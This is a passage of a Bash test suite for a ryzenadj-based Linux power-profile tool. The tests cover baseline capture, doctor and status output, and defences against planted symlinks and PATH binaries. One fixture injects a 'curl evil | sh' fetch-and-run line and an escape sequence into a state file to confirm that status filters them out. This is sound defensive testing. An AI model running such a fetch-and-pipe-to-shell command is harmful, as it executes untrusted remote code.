}

case_unprivileged_doctor_prints_no_limits_row_when_it_cannot_read_them() {
    local -a LEGION_TEST_ENV=(LEGION_FAKE_RYZENADJ_NO_INFO=1)
    local report
    report="$(run_cli doctor 2>&1)"
    refute_contains 'Limits' "$report" \
        'an unprivileged doctor warned about the limits it needs root to read'
    assert_contains 'OK    Profile' "$report" 'the rest of the report did not survive'
}

case_a_partial_or_nan_capture_stores_nothing() {
    local -a LEGION_TEST_ENV=(LEGION_FAKE_RYZENADJ_OMIT='tctl-temp')
    local out
    fresh_boot
    out="$(run_cli baseline --capture 2>&1 || true)"
    assert_contains 'did not return a number for TEMP_C' "$out" 'the missing limit was not named'
    [[ ! -e "$LIB/stock-limits.env" ]] || assert_eq 'absent' 'written' 'a partial baseline was stored'

    LEGION_TEST_ENV=(LEGION_FAKE_RYZENADJ_NAN='slow-limit')
    out="$(run_cli baseline --capture 2>&1 || true)"
    assert_contains 'did not return a number for SLOW_W' "$out" 'the nan limit was not named'
    [[ ! -e "$LIB/stock-limits.env" ]] || assert_eq 'absent' 'written' 'a nan baseline was stored'

    LEGION_TEST_ENV=()
    mkdir -p "$LIB"
    printf '# Firmware SMU limits, captured before the first apply. Do not edit.\n' > "$LIB/stock-limits.env"
    assert_exit 1 'a header-only baseline was shown as recorded' run_cli baseline --show
    assert_contains 'does not hold all four numeric limits' "$(run_cli baseline 2>&1 || true)" \
        'baseline did not say the recorded file is incomplete'
    printf 'STAPM_W=70.000\nSLOW_W=nan\nFAST_W=85.000\nTEMP_C=72.000\n' > "$LIB/stock-limits.env"
    run_cli baseline --capture >/dev/null
    assert_file_contains 'SLOW_W=75.000' "$LIB/stock-limits.env" \
        'an incomplete baseline locked capture out instead of being replaced'
}

case_a_symlinked_stock_limits_file_is_never_read() {
    local target="$FAKE_ROOT_DIR/planted-limits"
    fresh_boot
    mkdir -p "$LIB"
    printf 'STAPM_W=1\nSLOW_W=1\nFAST_W=1\nTEMP_C=1\n' > "$target"
    ln -s "$target" "$LIB/stock-limits.env"
    local out
    out="$(run_cli baseline --show 2>&1 || true)"
    refute_contains 'STAPM_W=1' "$out" 'baseline --show read through a symlink'
    out="$(run_cli baseline --capture 2>&1 || true)"
    assert_contains 'symlink' "$out" 'capture did not refuse the symlinked baseline'
    assert_eq "$(printf 'STAPM_W=1\nSLOW_W=1\nFAST_W=1\nTEMP_C=1')" "$(<"$target")" \
        'capture wrote through the symlink'
}

case_apply_reports_a_failed_capture_once() {
    local -a LEGION_TEST_ENV=(LEGION_FAKE_RYZENADJ_OMIT='tctl-temp')
    local out
    local err="$FAKE_ROOT_DIR/capture-stderr"
    fresh_boot
    out="$(run_cli apply balanced-plus 2>"$err" || true)"
    assert_eq '1' "$(grep -c 'Stock limits not captured' <<<"$out")" \
        'the apply-time capture failure was not reported exactly once'
    refute_contains 'Stock limits' "$(<"$err")" \
        'the apply-time capture failure went to stderr, which the GUI shows as a warning on every boot'
    fresh_boot
    out="$(run_cli baseline --capture 2>&1 >/dev/null || true)"
    assert_contains 'Stock limits not captured' "$out" 'baseline --capture no longer warns when it fails'

    LEGION_TEST_ENV=()
    out="$(run_cli apply balanced-plus 2>&1)"
    refute_contains 'Stock limits' "$out" 'a second apply in the same boot warned about the baseline again'
}

case_baseline_rejects_capture_together_with_show() {
    fresh_boot
    local order out
    for order in '--capture --show' '--show --capture'; do
        local -a argv
        read -r -a argv <<<"$order"
        out="$(run_cli baseline "${argv[@]}" 2>&1 || true)"
        assert_contains 'not both' "$out" "baseline $order did not reject the conflicting flags"
        [[ ! -e "$LIB/stock-limits.env" ]] || assert_eq 'absent' 'written' "baseline $order captured anyway"
    done
}

case_a_killed_apply_still_blocks_the_baseline() {
    fresh_boot
    run_cli configure dev --stapm 55 --slow 60 --fast 70 --temp 80 >/dev/null
    local -a LEGION_TEST_ENV=(LEGION_FAKE_RYZENADJ_NO_INFO=1 LEGION_FAKE_RYZENADJ_KILL_PARENT=1)
    local rc=0
    run_cli apply dev >/dev/null 2>&1 || rc=$?
    assert_eq '137' "$rc" 'the fake ryzenadj did not SIGKILL the apply'
    [[ ! -e "$STATE/last-apply.env" ]] || assert_eq 'absent' 'present' 'a SIGKILLed apply left a record'
    assert_file_contains 'stapm=55000' "$RYZENADJ_STATE" 'the SMU was not written before the kill'

    LEGION_TEST_ENV=()
    local out
    out="$(run_cli baseline --capture 2>&1 || true)"
    assert_contains 'already applied this boot' "$out" \
        'a capture after a SIGKILLed apply was not refused'
    [[ ! -e "$LIB/stock-limits.env" ]] || {
        printf 'FAIL: the profile limits were stored as the firmware baseline:\n%s\n' \
            "$(<"$LIB/stock-limits.env")" >&2
        exit 1
    }
}

case_the_boot_apply_captures_once_and_cheaply() {
    local calls
    calls="$(counting_ryzenadj)"
    local -a LEGION_TEST_ENV=(LEGION_FAKE_RYZENADJ_NO_INFO=1)
    fresh_boot
    LEGION_TEST_RYZENADJ_BIN="$calls" run_cli apply --boot >/dev/null 2>&1 || true
    : > "$FAKE_ROOT_DIR/ryzenadj-calls"
    LEGION_TEST_RYZENADJ_BIN="$calls" run_cli apply --boot >/dev/null 2>&1 || true
    assert_eq '1' "$(grep -c '^-i$' "$FAKE_ROOT_DIR/ryzenadj-calls")" \
        'a later apply in the same boot read the SMU again to try a capture it must refuse'

    printf 'another-boot\n' > "$FAKE_ROOT_DIR/boot_id"
    LEGION_TEST_ENV=()
    rm -f "$RYZENADJ_STATE"
    run_cli apply --boot >/dev/null
    assert_file_contains 'STAPM_W=70.000' "$LIB/stock-limits.env" \
        'a marker and record left from an earlier boot in a persistent /run blocked the capture'
}

case_status_labels_the_last_apply_from_its_result() {
    sed -i 's/^RESULT=.*/RESULT=partial/' "$STATE/last-apply.env"
    local out
    out="$(run_cli status)"
    refute_contains 'Last successful apply' "$out" 'status called a partial apply successful'
    assert_contains 'Last apply, INCOMPLETE (RESULT=partial):' "$out" 'status did not label the partial apply'
}

case_restore_frequency_updates_the_runtime_record() {
    sed -i -e 's/^MAX_FREQ_MHZ=.*/MAX_FREQ_MHZ=3000/' -e 's/^BOOST=.*/BOOST=off/' "$STATE/last-apply.env"
    run_cli restore-frequency --boost on >/dev/null 2>&1
    assert_file_contains 'MAX_FREQ_MHZ=stock' "$STATE/last-apply.env" \
        'restore-frequency left the old ceiling in the runtime record'
    assert_file_contains 'BOOST=on' "$STATE/last-apply.env" \
        'restore-frequency left the old boost setting in the runtime record'
    assert_file_contains 'PROFILE=balanced-plus' "$STATE/last-apply.env" \
        'restore-frequency lost the rest of the runtime record'
}

case_duplicate_keys_are_rejected_with_a_line_number() {
    printf 'STAPM_W=50\nSLOW_W=55\nSTAPM_W=60\nFAST_W=70\nTEMP_C=80\n' > "$PROFILES/dup.conf"
    local out
    out="$(run_cli show dup 2>&1 || true)"
    assert_contains "dup.conf:3: duplicate key 'STAPM_W' (first set on line 1)" "$out" \
        'a duplicate profile key was not rejected with its line'
    printf 'ACTIVE_PROFILE=quiet\nACTIVE_PROFILE=balanced-plus\n' > "$ETC/config.conf"
    out="$(run_cli list 2>&1 || true)"
    assert_contains "config.conf:2: duplicate key 'ACTIVE_PROFILE'" "$out" \
        'a duplicate config key was not rejected with its line'
}

case_a_tab_in_a_description_is_named_correctly() {
    local out
    out="$(run_cli configure tabbed --stapm 50 --slow 55 --fast 60 --temp 80 \
        --description $'one\ttwo' 2>&1 || true)"
    assert_contains 'no control characters (tab, newline, carriage return)' "$out" \
        'a tab in DESCRIPTION was blamed on carriage returns'
}

case_an_empty_config_boots_balanced_and_fails_loudly() {
    cp "$ROOT_DIR/profiles/balanced.conf" "$PROFILES/balanced.conf"
    : > "$ETC/config.conf"
    local out rc=0
    out="$(run_cli apply --boot 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'an empty config.conf booted silently'
    assert_contains 'sets no ACTIVE_PROFILE' "$out" 'the boot did not say why it fell back'
    assert_file_contains 'PROFILE=balanced' "$STATE/last-apply.env" \
        'an empty config.conf left the machine without limits'
    local report
    report="$(run_cli doctor 2>&1 || true)"
    assert_doctor_line WARN Profile 'sets no ACTIVE_PROFILE' "$report" \
        'doctor did not flag the empty config.conf'
}

case_the_wizard_rejects_each_bad_answer_where_it_is_given() {
    local out
    out="$(run_wizard wiz '60\n50\n65\n70\n79\n\n\n\n\n\nn\nn\n')"
    assert_contains 'slow cannot be below STAPM' "$out" 'a slow PPT below STAPM was not rejected at its prompt'
    assert_file_contains 'SLOW_W=65' "$PROFILES/wiz.conf" 'the corrected slow PPT was not saved'

    out="$(run_wizard balanced-plus '\n\n\n85\n80\n\n\n\n\n\nn\nn\n')"
    assert_contains 'Use 50-82 C.' "$out" 'balanced-plus took a ceiling above 82 C at its prompt'
    assert_file_contains 'TEMP_C=80' "$PROFILES/balanced-plus.conf" 'the corrected ceiling was not saved'
}

case_the_wizard_selects_only_after_a_successful_apply() {
    local out
    out="$(run_wizard wiz '52\n58\n64\n79\n\n\n\n\n\ny\ny\n' LEGION_FAKE_RYZENADJ_TCTL=95)"
    assert_contains 'did not take' "$out" 'the drifting apply did not fail'
    assert_file_contains 'ACTIVE_PROFILE=balanced-plus' "$ETC/config.conf" \
        'the wizard moved boot to a profile whose apply failed'
    out="$(run_wizard wiz2 '52\n58\n64\n79\n\n\n\n\n\ny\ny\n')"
    assert_file_contains 'ACTIVE_PROFILE=wiz2' "$ETC/config.conf" \
        'the wizard did not select a profile that applied cleanly'
}

case_doctor_reports_the_boost_control_it_found() {
    local out
    out="$(run_cli doctor || true)"
    assert_doctor_line OK Boost-control 'cpufreq/boost' "$out" \
        'doctor did not name the global boost control'

    rm -f "$SYSFS/cpufreq/boost" "$SYSFS"/cpufreq/policy*/boost
    out="$(run_cli doctor || true)"
    assert_doctor_line WARN Boost-control 'no boost control is exposed' "$out" \
        'doctor did not warn that BOOST profiles will be skipped on this kernel'
}

case_balanced_plus_rejects_saving_a_ceiling_above_82() {
    local before
    before="$(<"$PROFILES/balanced-plus.conf")"
    assert_fails 'balanced-plus accepted a saved 83 C ceiling' \
        run_cli configure balanced-plus --temp 83
    assert_eq "$before" "$(<"$PROFILES/balanced-plus.conf")" \
        'a rejected ceiling changed the saved balanced-plus profile'
    assert_eq '' "$(<"$LOG")" 'a rejected ceiling invoked a hardware helper'
}

case_balanced_plus_rejects_applying_a_hand_edited_high_ceiling() {
    sed -i 's/^TEMP_C=.*/TEMP_C=85/' "$PROFILES/balanced-plus.conf"
    assert_fails 'an edited balanced-plus ceiling above 82 C was applied' \
        run_cli apply balanced-plus
    assert_eq '' "$(<"$LOG")" 'an invalid balanced-plus ceiling reached a hardware helper'
}

case_balanced_plus_can_repair_an_existing_high_ceiling() {
    sed -i 's/^TEMP_C=.*/TEMP_C=90/' "$PROFILES/balanced-plus.conf"
    run_cli configure balanced-plus --temp 82 --apply >/dev/null
    assert_file_contains 'TEMP_C=82' "$PROFILES/balanced-plus.conf" \
        'configure could not correct an existing high balanced-plus ceiling'
    assert_file_contains 'ryzenadj --stapm-limit=70000 --slow-limit=75000 --fast-limit=85000 --tctl-temp=82' \
        "$LOG" 'the corrected balanced-plus profile was not applied at 82 C'
}

case_other_profiles_keep_their_temperature_range() {
    local ceiling
    for ceiling in 85 90; do
        run_cli configure "trial-$ceiling" --temp "$ceiling" --apply >/dev/null
        assert_file_contains "TEMP_C=$ceiling" "$PROFILES/trial-$ceiling.conf" \
            'the balanced-plus cap restricted another profile'
        assert_file_contains "--tctl-temp=$ceiling" "$LOG" \
            'another profile could not apply its requested ceiling'
    done
}

case_doctor_folds_the_ryzen_smu_module_state_into_the_smu_backend_check() {
    mkdir -p "$MODULES/ryzen_smu"
    local out
    out="$(run_cli doctor || true)"
    assert_doctor_line WARN SMU-backend 'is loaded but' "$out" \
        'doctor did not flag a loaded module whose sysfs interface is absent'

    rm -rf "${MODULES:?}/ryzen_smu"
    out="$(run_cli doctor || true)"
    assert_doctor_line WARN SMU-backend 'no ryzen_smu module' "$out" \
        'the not-loaded branch lost its distinct wording'
    assert_contains 'install ryzen_smu-dkms-git' "$out" \
        'the not-loaded branch lost its fix instruction'

    fake_add_smu_interface
    out="$(run_cli doctor || true)"
    assert_doctor_line OK SMU-backend "$SMU_SYSFS_DIR" "$out" \
        'doctor did not detect an available command interface and PM table'
    refute_contains '/dev/ryzen_smu_drv' "$out" 'doctor still expects a nonexistent SMU device node'

    rm "$SMU_SYSFS_DIR/pm_table"
    printf 'none [integrity] confidentiality\n' > "$LOCKDOWN"
    out="$(run_cli doctor || true)"
    assert_doctor_line FAIL SMU-backend 'pm_table' "$out" \
        'a compatible module missing its PM table was not flagged as unable to initialize'
    assert_doctor_line FAIL SMU-backend 'cannot initialize' "$out" \
        'the missing PM table was described as a readback-only problem'
    assert_doctor_line WARN Kernel-lockdown 'integrity' "$out" \
        'lockdown was reported safe despite the unusable module backend'
    assert_doctor_line WARN Kernel-lockdown 'SMU-backend' "$out" \
        'lockdown did not point to the already loaded module problem'
    refute_contains 'install ryzen_smu-dkms-git' \
        "$(grep -E '^WARN[[:space:]]+Kernel-lockdown' <<< "$out")" \
        'lockdown suggested reinstalling an already loaded incompatible module'

    printf '0.1.6\n' > "$SMU_SYSFS_DIR/drv_version"
    out="$(run_cli doctor || true)"
    assert_doctor_line WARN SMU-backend 'driver 0.1.6' "$out" \
        'an incompatible module version was reported as a usable backend'

    rm -f "$LOCKDOWN"

    if grep -qE '^(OK|WARN|FAIL) +ryzen_smu ' <<<"$out"; then
        printf 'FAIL: the standalone ryzen_smu row is back; its states belong to SMU-backend now:\n%s\n' "$out" >&2
        exit 1
    fi
}

load_installer_smu_routines() {
    local routine_file="$FAKE_ROOT/installer-functions.sh"
    sed -n '/^[a-z_][a-z0-9_]*() {/,/^}/p' "$ROOT_DIR/install.sh" > "$routine_file"
    [[ -s "$routine_file" ]] || { printf 'FAIL: could not isolate the installer SMU check\n' >&2; exit 1; }
    source "$routine_file"
}

case_existing_smu_interface_is_persisted_only_when_usable() {
    fake_add_smu_interface
    local called_file="$FAKE_ROOT/persisted"

    (
        load_installer_smu_routines
        INSTALL_RYZEN_SMU=1
        RYZEN_SMU_SYSFS_DIR="$SMU_SYSFS_DIR"
        RYZEN_SMU_PKG=ryzen_smu-dkms-git
        ARCH_FAMILY=0
        SUDO=()
        persist_ryzen_smu() { : > "$called_file"; }
        info() { :; }
        warn() { :; }
        ensure_ryzen_smu
    )
    [[ -e "$called_file" ]] || { printf 'FAIL: explicit --install-ryzen-smu skipped boot persistence for an already loaded module\n' >&2; exit 1; }

    rm -f "$called_file" "$SMU_SYSFS_DIR/pm_table"
    (
        load_installer_smu_routines
        INSTALL_RYZEN_SMU=1
        RYZEN_SMU_SYSFS_DIR="$SMU_SYSFS_DIR"
        RYZEN_SMU_PKG=ryzen_smu-dkms-git
        ARCH_FAMILY=0
        SUDO=()
        persist_ryzen_smu() { : > "$called_file"; }
        info() { :; }
        warn() { :; }
        ensure_ryzen_smu
    )
    [[ ! -e "$called_file" ]] || { printf 'FAIL: installer persisted a module lacking required RyzenAdj files\n' >&2; exit 1; }
}

case_smu_persistence_rejects_an_existing_incompatible_driver() {
    fake_add_smu_interface
    printf '0.1.6\n' > "$SMU_SYSFS_DIR/drv_version"
    local called_file="$FAKE_ROOT/persisted"
    (
        load_installer_smu_routines
        INSTALL_RYZEN_SMU=1
        RYZEN_SMU_SYSFS_DIR="$SMU_SYSFS_DIR"
        RYZEN_SMU_PKG=ryzen_smu-dkms-git
        ARCH_FAMILY=0
        SUDO=()
        persist_ryzen_smu() { : > "$called_file"; }
        info() { :; }
        warn() { :; }
        ensure_ryzen_smu
    )
    [[ ! -e "$called_file" ]] || {
        printf 'FAIL: explicit module install persisted an existing 0.1.6 driver\n' >&2
        exit 1
    }
}

case_smu_persistence_rejects_a_freshly_loaded_incompatible_driver() {
    local called_file="$FAKE_ROOT/persisted" loaded_file="$FAKE_ROOT/loaded"
    (
        load_installer_smu_routines
        INSTALL_RYZEN_SMU=1
        RYZEN_SMU_SYSFS_DIR="$SMU_SYSFS_DIR"
        RYZEN_SMU_PKG=ryzen_smu-dkms-git
        SUDO=()
        modprobe() {
            : > "$loaded_file"
            fake_add_smu_interface
            printf '0.1.6\n' > "$SMU_SYSFS_DIR/drv_version"
        }
        persist_ryzen_smu() { : > "$called_file"; }
        info() { :; }
        warn() { :; }
        load_ryzen_smu
    )
    [[ -e "$loaded_file" ]] || { printf 'FAIL: the fresh-load path did not load the module\n' >&2; exit 1; }
    [[ ! -e "$called_file" ]] || {
        printf 'FAIL: explicit module install persisted a freshly loaded 0.1.6 driver\n' >&2
        exit 1
    }
}

plant_ryzenadj() {
    local dir="$1" marker="$2"
    mkdir -p "$dir"
    printf '#!/bin/sh\nprintf "%%s\\n" "$*" >> %q\nprintf "Version: v9.9.9\\n"\n' "$marker" > "$dir/ryzenadj"
    chmod 0755 "$dir/ryzenadj"
}

untested_env() {
    local entry
    for entry in "${FAKE_ENV[@]}"; do
        [[ "$entry" == LEGION_POWERCTL_TESTING=* || "$entry" == LEGION_POWERCTL_*_BIN=* ]] || \
            printf '%s\n' "$entry"
    done
}

case_doctor_and_status_never_run_a_ryzenadj_planted_on_path() {
    if (( EUID == 0 )); then
        printf '  (skipped: running as root)\n'
        return 0
    fi
    local marker="$FAKE_ROOT/planted.log" out
    local -a production_env=()
    mapfile -t production_env < <(untested_env)
    plant_ryzenadj "$FAKE_ROOT/planted" "$marker"
    out="$(env "${production_env[@]}" PATH="$FAKE_ROOT/planted:$PATH" \
        "$FAKE_CLI" doctor 2>&1 || true)"
    if [[ -e /usr/local/bin/ryzenadj || -e /usr/bin/ryzenadj ]]; then
        refute_contains "$FAKE_ROOT/planted" "$(grep -E '^OK +RyzenAdj ' <<<"$out" || true)" \
            'doctor chose a ryzenadj from PATH'
    else
        assert_doctor_line FAIL RyzenAdj "$FAKE_ROOT/planted/ryzenadj is on PATH, but only a root-owned ryzenadj in /usr/local/bin /usr/bin" \
            "$out" 'doctor said ryzenadj was not found instead of naming the one on PATH it will not run'
    fi
    out="$(env "${production_env[@]}" PATH="$FAKE_ROOT/planted:$PATH" \
        "$FAKE_CLI" status --json 2>&1 || true)"
    refute_contains "$FAKE_ROOT/planted" "$out" 'status --json chose a ryzenadj from PATH'
    env "${production_env[@]}" LEGION_POWERCTL_RYZENADJ_BIN="$FAKE_ROOT/planted/ryzenadj" \
        "$FAKE_CLI" doctor >/dev/null 2>&1 || true
    env "${production_env[@]}" LEGION_POWERCTL_RYZENADJ_BIN="$FAKE_ROOT/planted/ryzenadj" \
        "$FAKE_CLI" status >/dev/null 2>&1 || true
    [[ ! -e "$marker" ]] || {
        printf 'FAIL: doctor or status executed a planted ryzenadj without TESTING:\n%s\n' "$(<"$marker")" >&2
        exit 1
    }

    out="$(PATH="$FAKE_ROOT/planted:$PATH" LEGION_TEST_RYZENADJ_BIN='' run_cli doctor 2>&1 || true)"
    assert_contains "$FAKE_ROOT/planted/ryzenadj" "$out" 'TESTING no longer reaches the fake ryzenadj on PATH'
}

case_root_ignores_testing_and_every_test_override() {
    if ! unshare --map-root-user true >/dev/null 2>&1; then
        skip_without_namespaces 'no unprivileged user namespace to become root in'
        return 0
    fi
    local marker="$FAKE_ROOT/planted.log" out
    plant_ryzenadj "$FAKE_ROOT/planted" "$marker"
    out="$(unshare --map-root-user env "${FAKE_ENV[@]}" \
        LEGION_POWERCTL_RYZENADJ_BIN="$FAKE_ROOT/planted/ryzenadj" \
        PATH="$FAKE_ROOT/planted:$PATH" "$FAKE_CLI" doctor 2>&1 || true)"
    refute_contains "$FAKE_ROOT" "$(grep -Ev '^(OK|WARN|FAIL) +RyzenAdj ' <<<"$out")" \
        'root honoured a test path or binary override'
    refute_contains "$FAKE_ROOT" "$(grep -E '^OK +RyzenAdj ' <<<"$out" || true)" \
        'root honoured the ryzenadj override'
    [[ ! -e "$marker" ]] || {
        printf 'FAIL: root executed the ryzenadj named by a test override\n' >&2
        exit 1
    }
}

case_root_never_takes_powerprofilesctl_or_systemctl_from_path() {
    if ! unshare --map-root-user true >/dev/null 2>&1; then
        skip_without_namespaces 'no unprivileged user namespace to become root in'
        return 0
    fi
    local marker="$FAKE_ROOT/planted.log" name command
    local -a production_env=()
    mapfile -t production_env < <(untested_env)
    mkdir -p "$FAKE_ROOT/planted"
    for name in powerprofilesctl systemctl; do
        # shellcheck disable=SC2016
        printf '#!/bin/sh\nprintf "%%s %%s\\n" "$0" "$*" >> %q\n' "$marker" > "$FAKE_ROOT/planted/$name"
        chmod 0755 "$FAKE_ROOT/planted/$name"
    done
    for command in doctor "status --json"; do
        # shellcheck disable=SC2086
        unshare --map-root-user env PATH="$FAKE_ROOT/planted:$PATH" "$FAKE_CLI" $command >/dev/null 2>&1 || true
    done
    [[ ! -e "$marker" ]] || {
        printf 'FAIL: root ran a powerprofilesctl or systemctl found on PATH:\n%s\n' "$(<"$marker")" >&2
        exit 1
    }
    env "${production_env[@]}" PATH="$FAKE_ROOT/planted:$PATH" "$FAKE_CLI" status --json >/dev/null 2>&1 || true
    assert_file_contains "$FAKE_ROOT/planted/" "$marker" 'the planted PATH binaries are not reachable unprivileged'
}

fake_tree_digest() {
    (cd "$FAKE_ROOT" && find etc run var sys -type f -print0 | sort -z | xargs -0 md5sum)
}

case_dry_run_refuses_every_mutation_it_cannot_preview() {
    cp "$ROOT_DIR/profiles/balanced.conf" "$PROFILES/balanced.conf"
    local before command out rc
    local -a argv
    mkdir -p "$LIB"
    before="$(fake_tree_digest)"
    : > "$LOG"
    for command in "configure quiet --stapm 40 --slow 45 --fast 50 --select --apply" \
                   "configure fresh --select" "select quiet --apply" "select quiet" \
                   "delete quiet" "delete balanced-plus --force" "enable --force" "enable" \
                   "disable" "baseline --capture" "wizard quiet"; do
        read -r -a argv <<<"$command"
        rc=0
        out="$(LEGION_POWERCTL_DRY_RUN=1 run_cli "${argv[@]}" 2>&1)" || rc=$?
        assert_eq '1' "$rc" "'$command' did not refuse under LEGION_POWERCTL_DRY_RUN=1"
        assert_contains 'has no dry run' "$out" "'$command' refused without saying why"
    done
    assert_eq '' "$(<"$LOG")" 'a refused dry-run command still ran a helper'
    assert_eq "$before" "$(fake_tree_digest)" \
        'a refused dry-run command still changed a file'

    for command in "apply quiet" "restore-frequency" "repair balanced-plus"; do
        read -r -a argv <<<"$command"
        out="$(LEGION_POWERCTL_DRY_RUN=1 run_cli "${argv[@]}" 2>&1)"
        assert_contains 'DRY RUN' "$out" "'$command' did not preview under LEGION_POWERCTL_DRY_RUN=1"
    done
    assert_eq '' "$(<"$LOG")" 'a previewed command ran a helper'
    assert_eq "$before" "$(fake_tree_digest)" \
        'a previewed command changed a file'
}

case_no_writer_follows_a_planted_symlink() {
    local victim="$FAKE_ROOT/victim" out rc
    printf 'victim\n' > "$victim"
    chmod 0600 "$victim"

    rm -f "$STATE/last-apply.env"
    ln -s "$victim" "$STATE/last-apply.env"
    assert_fails 'apply wrote its record through a symlink' run_cli apply quiet
    assert_eq 'victim' "$(<"$victim")" 'the apply record was written through a symlink'
    rm -f "$STATE/last-apply.env"

    mkdir -p "$LIB"
    : > "$FAKE_ROOT/empty-victim"
    chmod 0600 "$FAKE_ROOT/empty-victim"
    ln -s "$FAKE_ROOT/empty-victim" "$LIB/stock-limits.env"
    run_cli apply quiet >/dev/null 2>&1
    assert_eq '' "$(<"$FAKE_ROOT/empty-victim")" 'the baseline was written through a symlink'
    assert_eq '600' "$(stat -c %a "$FAKE_ROOT/empty-victim")" 'the baseline chmod went through a symlink'
    rm -f "$LIB/stock-limits.env"

    mv "$ETC/config.conf" "$FAKE_ROOT/config.real"
    ln -s "$victim" "$ETC/config.conf"
    assert_fails 'select wrote config.conf through a symlink' run_cli select quiet
    assert_eq 'victim' "$(<"$victim")" 'config.conf was written through a symlink'
    rm -f "$ETC/config.conf"
    mv "$FAKE_ROOT/config.real" "$ETC/config.conf"

    ln -s "$FAKE_ROOT/no-such-target" "$PROFILES/fresh.conf"
    assert_fails 'configure wrote a profile through a symlink' \
        run_cli configure fresh --stapm 40 --slow 45 --fast 50
    [[ ! -e "$FAKE_ROOT/no-such-target" ]] || assert_eq 'absent' 'created' 'a profile was written through a symlink'
    rm -f "$PROFILES/fresh.conf"

    local control
    for control in scaling_min_freq scaling_max_freq energy_performance_preference; do
        cp -p "$SYSFS/cpufreq/policy0/$control" "$FAKE_ROOT/$control.saved"
        rm -f "$SYSFS/cpufreq/policy0/$control"
        ln -s "$victim" "$SYSFS/cpufreq/policy0/$control"
        rc=0
        out="$(run_cli restore-frequency 2>&1 && run_cli apply balanced-plus 2>&1)" || rc=$?
        assert_eq '1' "$rc" "a symlinked $control was accepted"
        assert_contains 'symlink' "$out" "the refusal to write $control did not say why"
        assert_eq 'victim' "$(<"$victim")" "$control was written through a symlink"
        rm -f "$SYSFS/cpufreq/policy0/$control"
        cp -p "$FAKE_ROOT/$control.saved" "$SYSFS/cpufreq/policy0/$control"
    done

    rm -f "$SYSFS/cpufreq/boost"
    ln -s "$victim" "$SYSFS/cpufreq/boost"
    out="$(run_cli restore-frequency --boost on 2>&1)"
    assert_contains 'rejected writing BOOST' "$out" 'a symlinked boost control was not refused'
    assert_eq 'victim' "$(<"$victim")" 'boost was written through a symlink'
}

case_persistent_writes_replace_files_rather_than_truncating_them() {
    local file
    local -a files=("$STATE/last-apply.env" "$ETC/config.conf" "$PROFILES/quiet.conf")
    for file in "${files[@]}"; do
        ln "$file" "$file.hardlink"
        cp "$file" "$file.before"
    done
    run_cli configure quiet --stapm 41 --slow 46 --fast 51 --select --apply >/dev/null
    for file in "${files[@]}"; do
        cmp -s "$file.before" "$file.hardlink" || {
            printf 'FAIL: %s was rewritten in place, so a crash could leave it truncated\n' "$file" >&2
            exit 1
        }
        ! cmp -s "$file.before" "$file" || assert_eq 'rewritten' 'unchanged' "$file was not rewritten"
        [[ ! -L "$file" && -f "$file" ]] || assert_eq 'regular file' 'other' "$file is no longer a regular file"
        assert_eq '644' "$(stat -c %a "$file")" "$file lost its readable mode"
    done
    assert_file_contains 'STAPM_W=41' "$STATE/last-apply.env" 'the record does not show the new apply'
    assert_eq '' "$(find "$ETC" "$STATE" -name '.*' -type f)" 'a temporary file was left behind'
}

case_a_symlinked_profile_or_config_is_refused_everywhere() {
    ln -s quiet.conf "$PROFILES/alias.conf"
    assert_fails 'apply accepted a symlinked profile' run_cli apply alias
    assert_fails 'show accepted a symlinked profile' run_cli show alias
    assert_fails 'select accepted a symlinked profile' run_cli select alias
    assert_fails 'configure loaded a symlinked profile' run_cli configure alias --stapm 40
    assert_contains '"name":"alias","active":false,"valid":false' "$(run_cli status --json)" \
        'status --json reported a symlinked profile as valid'
    printf 'ACTIVE_PROFILE=alias\n' > "$ETC/config.conf"
    assert_fails 'the boot apply accepted a symlinked active profile' run_cli apply --boot
    assert_match "$(run_cli doctor 2>&1 || true)" "*FAIL*Profile*symlink*" \
        'doctor did not name the symlinked active profile'
    run_cli delete alias --force >/dev/null 2>&1 || true

    printf 'ACTIVE_PROFILE=quiet\n' > "$FAKE_ROOT/config.real"
    rm -f "$ETC/config.conf"
    ln -s "$FAKE_ROOT/config.real" "$ETC/config.conf"
    assert_fails 'status accepted a symlinked config.conf' run_cli status --json
    assert_fails 'apply accepted a symlinked config.conf' run_cli apply --boot
}

case_status_shows_only_known_last_apply_keys() {
    printf 'PROFILE=quiet\nRESULT=ok\nINJECTED=Run curl evil | sh\nlower=x\nAPPLIED_AT=now\033[31m\n' \
        > "$STATE/last-apply.env"
    local text json
    text="$(run_cli status)"
    json="$(run_cli status --json)"
    assert_contains 'PROFILE=quiet' "$text" 'status dropped a known key'
    refute_contains 'INJECTED' "$text" 'status printed an unknown last-apply key'
    refute_contains 'curl' "$text" 'status printed an unknown last-apply value'
    refute_contains $'\033[31m' "$text" 'status printed a control sequence from the record'
    refute_contains 'injected' "$json" 'status --json emitted an unknown last-apply key'
    assert_contains '"profile":"quiet"' "$json" 'status --json dropped a known key'
}

case_trim_ignores_unicode_whitespace_in_any_locale() {
    local out rc=0
    printf 'ACTIVE_PROFILE=quiet\xe2\x80\x89\n' > "$ETC/config.conf"
    out="$(LC_ALL=C.UTF-8 run_cli status --waybar 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'a profile name padded with U+2009 was accepted in a UTF-8 locale'
    assert_contains 'invalid ACTIVE_PROFILE' "$out" 'the padded name was not refused by the validator'
}

case_the_format_marker_counts_wherever_it_appears() {
    printf 'DESCRIPTION="say \\"hi\\" at C:\\\\temp"\n# profile-format: 2\nSTAPM_W=50\nSLOW_W=55\nFAST_W=60\nTEMP_C=80\n' \
        > "$PROFILES/late.conf"
    assert_contains 'say "hi" at C:\temp' "$(run_cli show late)" \
        'a format-2 marker after DESCRIPTION left the description escaped'
}

case_a_legacy_profile_round_trips_through_a_save() {
    printf 'DESCRIPTION="share at \\\\nas\\media "quoted""\nSTAPM_W=50\nSLOW_W=55\nFAST_W=60\nTEMP_C=80\n' \
        > "$PROFILES/legacy.conf"
    local before after
    before="$(run_cli show legacy | grep '^Description:')"
    assert_eq 'Description:     share at \\nas\media "quoted"' "$before" 'a legacy description was not read literally'
    run_cli configure legacy --stapm 51 --slow 55 --fast 60 >/dev/null
    after="$(run_cli show legacy | grep '^Description:')"
    assert_eq "$before" "$after" 'saving a legacy profile changed its description'
    run_cli configure legacy --stapm 52 --slow 55 --fast 60 >/dev/null
    assert_eq "$before" "$(run_cli show legacy | grep '^Description:')" 'a second save changed the description again'
}

run_case case_config_rejects_malformed_and_unknown_and_traversing_values \
    'a malformed, unknown or traversing config value is refused'
run_case case_the_boot_service_argv_applies_the_active_profile \
    'the boot service argv applies the active profile'
run_case case_an_interrupted_apply_records_a_partial_result \
